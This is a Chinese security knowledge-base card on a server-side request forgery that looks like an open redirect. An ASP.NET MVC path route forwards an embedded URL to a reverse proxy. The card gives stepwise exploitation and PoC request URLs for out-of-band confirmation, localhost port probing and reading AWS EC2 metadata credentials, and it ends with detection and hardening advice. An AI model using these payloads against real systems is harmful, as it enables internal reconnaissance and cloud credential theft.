---
id: web-generic-ssrf-open-redirect-path-route-proxy-imds-identity-credentials
title: 开放重定向表象实为服务端 SSRF：ASP.NET MVC 路径路由把路径里的 http(s) URL 当上游目标交给 proxy_pass，RequestBin 双 IP X-Forwarded-For 证实服务端请求 → 端口扫描 / AWS EC2 元数据 identity-credentials 凭证
type: scenario
domain: web
path: web/generic/ssrf
technique: path-route-open-redirect-server-side-ssrf-imds-identity-credentials
tags:
- ssrf
- open-redirect
- aspnet
- mvc
- routing
- proxy-pass
- iis
- cloudfront
- aws
- imds
- metadata
- credential
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1311
  verified_at: '2026-12-15T21:39:59+08:00'
  notes: 已对照原文全文与8张图核对：IIS/10.0+ASP.NET 头、RequestBin 回调双 IP X-Forwarded-For 与 RestSharp UA 证实服务端请求、127.0.0.1:21 状态000、CloudFront 头、169.254.169.254 meta-data 目录、public-keys/0/openssh-key 公钥、identity-credentials/ec2/security-credentials/ec2-instance 凭证 JSON(AWS-HMAC/ASIA...) 均与原文一致；路由与 proxy_pass 逻辑为原文作者按行为反推并已在卡内注明；原文无CVE、无明确受影响版本；未复跑
url: /docs/web/generic/ssrf/web-generic-ssrf-open-redirect-path-route-proxy-imds-identity-credentials/
draft: false
kb_aliases:
- 301 重定向 SSRF
- 开放重定向升级 SSRF
- URL 路径代理 SSRF
- MVC 路由 SSRF
- proxy_pass 路径 SSRF
- 服务端重定向 SSRF
- X-Forwarded-For 双 IP 确认服务端请求
- identity-credentials EC2 凭证
---

## 一句话结论

ASP.NET Core MVC 的 `/myaccount/<url>` 类路径路由把路径里的 `http(s)://...` 原样传给上游反向代理（nginx `proxy_pass` 误配），浏览器访问时表现像「301 开放重定向」，但请求实际由服务器发出——用 RequestBin 回连看到 `X-Forwarded-For` 有两个 IP（攻击者 IP + 服务器自身 IP）即可确认是服务端重定向、即 SSRF；随后用 200/000 状态差探内网端口，并直接读取 `http://169.254.169.254/latest/meta-data/` 与 `identity-credentials/ec2/security-credentials/ec2-instance` 拿到 AWS 临时凭证。

## 原理

- ASP.NET Core MVC 用路由中间件把请求路径映射到 controller/action。原文应用的路由行为（作者反推）形如：`/myaccount` → myaccountApi 的 MyProfile；`/myaccount/^(http|https)://(.*)` → 执行 MyProfile 并把匹配到的 URL 原样传给上游；其他 `/myaccount/*` 不匹配也走 MyProfile——像是留在生产环境的测试代码。
- 上游 nginx 配置（原文按行为推断）为 `location /myaccount/* { proxy_set_header ...; proxy_pass http://<上游值>/; }` 一类规则：MVC action 传入的值（路径里的完整 URL）被当成上游目标。访问 `https://target/myaccount/http://xxx` 时，redacted.com 的 IIS/MVC 先处理，再由上游代理替客户端请求 `http://xxx` 并回传结果。
- 因此浏览器看到的是「访问 `/myaccount/http://evilzone.org` 会跳到 evilzone.org、地址栏仍是 `target/myaccount/http://evilzone.org`」，表象是开放重定向，实质是服务端请求（server-side redirect）= SSRF。
- **如何确认是服务端而非客户端重定向**：把路径里的 URL 指向 OOB 记录器（原文用 RequestBin，也可 Burp Collaborator）。回调请求来自服务器端；其 `X-Forwarded-For` 为两个 IP——第一个是发起者（攻击者）IP，第二个属于 target 的 IP（上游代理服务器自己）；`User-Agent` 为服务端 .NET HTTP 客户端 RestSharp/106.6.7.0。纯客户端 302 不会有这条服务器侧回连。
- **指纹线索**：响应头 `Server: Microsoft-IIS/10.0`、`X-Powered-By: ASP.NET`；`Via: 1.1 ...cloudfront.net (CloudFront)`、`X-Amz-Cf-Id`、`X-Cache: Miss from cloudfront` 说明站点在 AWS CloudFront 后 → 目标很可能在 AWS EC2 上 → 试实例元数据。
- **内网探测**：`/myaccount/http://127.0.0.1:80` 返回 200 OK（端口开）；`/myaccount/http://127.0.0.1:21` 的 Burp 原生响应为 `HTTP/1.1 000 Content-Length: 0`（连接失败/被过滤时状态码 000，可与 200 区分）。
- **元数据**：EC2 实例元数据服务（IMDSv1）在 `169.254.169.254`。`/latest/meta-data/` 列出目录（ami-id、events/、hostname、iam/、identity-credentials/、instance-id、instance-type、public-keys/ 等）；`/latest/meta-data/public-keys/0/openssh-key` 泄露实例 SSH 公钥（ssh-rsa ...）；`/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance` 返回临时凭证 JSON（Code: Success、Type: AWS-HMAC、AccessKeyId 为 `ASIA...`、SecretAccessKey、Token、Expiration）。该凭证是 EC2 实例身份凭证（identity-credentials），原文案例中实例所绑角色权限非常有限，未继续调用 AWS API。

## 触发条件

- 应用把 URL 路径段当成上游请求目标：如 `/xxx/<http(s)://...>` 路由 + 反向代理/HTTP 客户端直接按传入 URL 发请求（MVC 路由与 `proxy_pass` 规则错配，测试代码上了生产）。
- 服务端可出网（能访问攻击者 OOB 域名）且能访问内网/链路本地地址。
- 目标是 AWS EC2 实例并使用 IMDS（IMDSv1 无需请求头直接 GET）；实例绑定了角色或身份凭证才会返回 `ASIA...` 临时凭证。
- 攻击者能观察 OOB 回连（RequestBin/Burp Collaborator/自建记录器）以确认服务端请求。

## 利用步骤

1. 路由探测：访问 `/myaccount/xyyyz` 得 301 回 `/myaccount`；访问 `/myaccount/http://evilzone.org` 被带往 evilzone.org 而地址栏仍是原路径 → 怀疑路径可携带 URL。
2. OOB 确认服务端请求：请求 `https://target/myaccount/https://<RequestBin 域名>/`，记录器收到回连请求，`X-Forwarded-For: <攻击者IP>, <服务器IP>`（两个 IP）、UA 为服务端 RestSharp → 服务端重定向 = SSRF。
3. 内网端口探测：`/myaccount/http://127.0.0.1:80` → 200；`/myaccount/http://127.0.0.1:21` → 状态 000，用 200/000 差区分开/关端口。
4. 响应头见 CloudFront 特征（Via/X-Amz-Cf-Id/X-Cache）→ 目标在 AWS。
5. 读元数据：`/myaccount/http://169.254.169.254/latest/meta-data` 得目录列表；`/myaccount/http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key` 得 ssh-rsa 公钥。
6. 取凭证：`/myaccount/http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance` → JSON 含 AccessKeyId/SecretAccessKey/Token/Expiration；配给 AWS CLI 可验证身份并按权限枚举（本例角色权限很低，风险有限）。

## PoC

```text
# 1) 路径里拼 URL 观察异常
https://target/myaccount/xyz                    -> 301 回到 /myaccount
https://target/myaccount/http://evilzone.org   -> 页面被带往 evilzone.org（地址栏仍为原路径）

# 2) OOB 确认服务端请求（RequestBin / Burp Collaborator）
https://target/myaccount/https://<oob-id>.pipedream.net/
回调请求头：X-Forwarded-For: <attacker_ip>, <target_server_ip>
            User-Agent: RestSharp/106.6.7.0 ...

# 3) SSRF 内网端口探测（200 vs 000）
https://target/myaccount/http://127.0.0.1:80   -> 200 OK
https://target/myaccount/http://127.0.0.1:21   -> HTTP/1.1 000 Content-Length: 0

# 4) AWS EC2 元数据与凭证
https://target/myaccount/http://169.254.169.254/latest/meta-data
https://target/myaccount/http://169.254.169.254/latest/meta-data/public-keys/0/openssh-key
https://target/myaccount/http://169.254.169.254/latest/meta-data/identity-credentials/ec2/security-credentials/ec2-instance
```

## 变体与关联

- 变体：同一思路适用于其它「路径里带 URL 的代理路由」（`/proxy/http://...`、`/api/fetch/<url>`）或跟进重定向才能触发的场景；OOB 确认手段可换 Collaborator/DNSLog/自建 nginx 日志。
- 变体：确认服务端请求后按常规 SSRF 扩展——`127.0.0.1` 端口扫描、内网服务、云元数据；AWS 凭证路径还可试 `/latest/meta-data/iam/security-credentials/`（按角色名读）。
- 关联：[[cloud-metadata-ssrf-imdsv1-iam-credential]]（SSRF→IMDSv1→IAM 临时凭证→AWS API 的完整接管链）、[[web-generic-ssrf-cloud-metadata]]（云元数据 SSRF 通用卡）、[[web-generic-ssrf-host-header-routing-ssrf]]（另一种代理路由型 SSRF）、[[web-java-component-geoserver-cve-2021-40822-testwfspost-ssrf-imds]]（同样用 identity-credentials 端点取凭证的组件入口卡）、[[defense-detection-aws-ssrf-imds-detection]]（检测）。

## 检测与防御

- 检测：访问/代理日志出现路径夹带 `http://`、`https://` 或内网/元数据 IP 的请求；服务器对攻击者域名的出站请求；对 `169.254.169.254` 或 `identity-credentials` 的访问；凭证被外部使用时 GuardDuty 报 `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`。
- 防御：删除测试路由并做代码评审；路由层只接受白名单路径段，代理/HTTP 客户端不直接使用用户传入整体 URL（固定上游后仅拼路径）；出站阻断链路本地地址；EC2 强制 IMDSv2 并把 HttpPutResponseHopLimit 设 1，实例角色最小权限或不用时不绑角色。
